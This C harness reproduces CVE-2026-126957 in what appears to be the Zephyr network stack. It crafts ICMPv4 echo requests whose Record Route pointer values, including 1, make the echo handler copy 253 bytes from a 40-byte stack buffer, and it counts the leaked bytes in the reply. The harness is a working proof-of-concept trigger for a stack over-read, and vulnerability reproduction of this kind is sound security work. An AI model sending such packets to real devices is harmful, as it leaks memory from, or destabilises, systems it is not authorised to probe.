/*
 * R26, class A. CVE-2026-126957: an ICMPv4 echo request with a Record Route option is given to net_ipv4_input() of the
 * port, unmodified, on a dummy interface (the setup follows tests/net/icmpv4 of the port). The echo handler copies
 * "pointer - 4" bytes, an 8-bit difference, from uint8_t opt_data[40] on the stack of net_ipv4_parse_hdr_options().
 */
#include <zephyr/logging/log.h>
LOG_MODULE_REGISTER(orig_icmp, LOG_LEVEL_NONE); /* net_private.h needs a log module, as in the test of the port */
#include "harness.h"
#include <zephyr/net/net_if.h>
#include <zephyr/net/net_pkt.h>
#include <zephyr/net/dummy.h>
#include <zephyr/net/ethernet.h>
#include "net_private.h"
#include "icmpv4.h"
#include "ipv4.h"

static struct in_addr my_addr = { { { 192, 0, 2, 1 } } };
static struct net_if *iface;
static volatile int reply_len, reply_seen, reply_opt_bytes_not_in_request;
static uint8_t req[400], rep[600];
static int req_len;

struct ctx { uint8_t mac[6]; };
static struct ctx ctx_data;
static int dev_init(const struct device *dev) { ARG_UNUSED(dev); return 0; }
static void if_init(struct net_if *i)
{
	static uint8_t mac[6] = { 0x00, 0x00, 0x5E, 0x00, 0x53, 0x01 };

	net_if_set_link_addr(i, mac, 6, NET_LINK_ETHERNET);
}
static int tester_send(const struct device *dev, struct net_pkt *pkt)
{
	size_t n = net_pkt_get_len(pkt);

	ARG_UNUSED(dev);
	reply_seen++; reply_len = (int)n;
	if (n <= sizeof(rep)) {
		int ihl, extra = 0;

		net_pkt_cursor_init(pkt); net_pkt_read(pkt, rep, n);
		ihl = (rep[0] & 0x0f) * 4;
		/* bytes of the reply header options that are neither zero nor one of the two addresses */
		for (int i = 23; i < ihl && i < (int)n; i++) { if (rep[i] != 0 && rep[i] != 192 && rep[i] != 2 && rep[i] != 1) { extra++; } }
		reply_opt_bytes_not_in_request = extra;
	}
	return 0;
}
static struct dummy_api if_api = { .iface_api.init = if_init, .send = tester_send };
NET_DEVICE_INIT(orig_icmp, "orig_icmp", dev_init, NULL, &ctx_data, NULL, CONFIG_KERNEL_INIT_PRIORITY_DEFAULT, &if_api, DUMMY_L2,
		NET_L2_GET_CTX_TYPE(DUMMY_L2), 1500);

static uint16_t csum(const uint8_t *p, int n)
{
	uint32_t s = 0;

	for (int i = 0; i + 1 < n; i += 2) { s += (uint32_t)((p[i] << 8) | p[i + 1]); }
	if (n & 1) { s += (uint32_t)(p[n - 1] << 8); }
	while (s >> 16) { s = (s & 0xffff) + (s >> 16); }
	return (uint16_t)~s;
}
static void build(uint8_t rr_pointer, int payload)
{
	static const uint8_t ip[] = { 0x48, 0x00, 0, 0, 0x00, 0x01, 0x40, 0x00, 0x40, 0x01, 0, 0, 192, 0, 2, 2, 192, 0, 2, 1 };
	uint16_t c;

	memset(req, 0, sizeof(req)); memcpy(req, ip, sizeof(ip));
	req[20] = 0x07; req[21] = 11; req[22] = rr_pointer;   /* Record Route, length 11, pointer; 8 bytes of route data; end of options */
	req[32] = 0x08;                                       /* echo request */
	req[36] = 0x12; req[37] = 0x34; req[39] = 0x01;
	for (int i = 0; i < payload; i++) { req[40 + i] = 0xA5; }
	req_len = 40 + payload; req[2] = (uint8_t)(req_len >> 8); req[3] = (uint8_t)req_len;
	c = csum(req, 32); req[10] = (uint8_t)(c >> 8); req[11] = (uint8_t)c;
	c = csum(req + 32, 8 + payload); req[34] = (uint8_t)(c >> 8); req[35] = (uint8_t)c;
}
static void t_icmp(void)
{
	struct net_pkt *pkt;

	build((uint8_t)arg, 300);
	pkt = net_pkt_alloc_with_buffer(iface, req_len, AF_INET, IPPROTO_ICMP, K_MSEC(200));
	if (pkt == NULL) { res = -7777; return; }
	net_pkt_write(pkt, req, req_len); net_pkt_set_overwrite(pkt, true); net_pkt_cursor_init(pkt);
	res = net_ipv4_input(pkt, false);
	if (res != NET_OK) { net_pkt_unref(pkt); }
	k_sleep(K_MSEC(300));
}

int main(void)
{
	static const int ptr[] = { 4, 8, 1 };
	char what[200];

	k_sleep(K_MSEC(200));
	iface = net_if_get_first_by_type(&NET_L2_GET_NAME(DUMMY));
	printk("SETUP|iface=%d|addr_added=%d\n", iface != NULL, net_if_ipv4_addr_add(iface, &my_addr, NET_ADDR_MANUAL, 0) != NULL);
	for (size_t i = 0; i < ARRAY_SIZE(ptr); i++) {
		const char *o;

		reply_len = reply_seen = reply_opt_bytes_not_in_request = 0;
		o = run(t_icmp, ptr[i]);
		snprintk(what, sizeof(what), "opt_data[40] on stack; Record Route pointer=%d; bytes copied from offset 1=%d; reply_seen=%d reply_len=%d other_option_bytes=%d",
			 ptr[i], (uint8_t)(ptr[i] - 4), reply_seen, reply_len, reply_opt_bytes_not_in_request);
		ROW("CVE-2026-126957", "net_ipv4_input (ICMPv4 echo, Record Route)", what, o);
	}
	printk("DONE|orig_icmp\n");
	return 0;
}
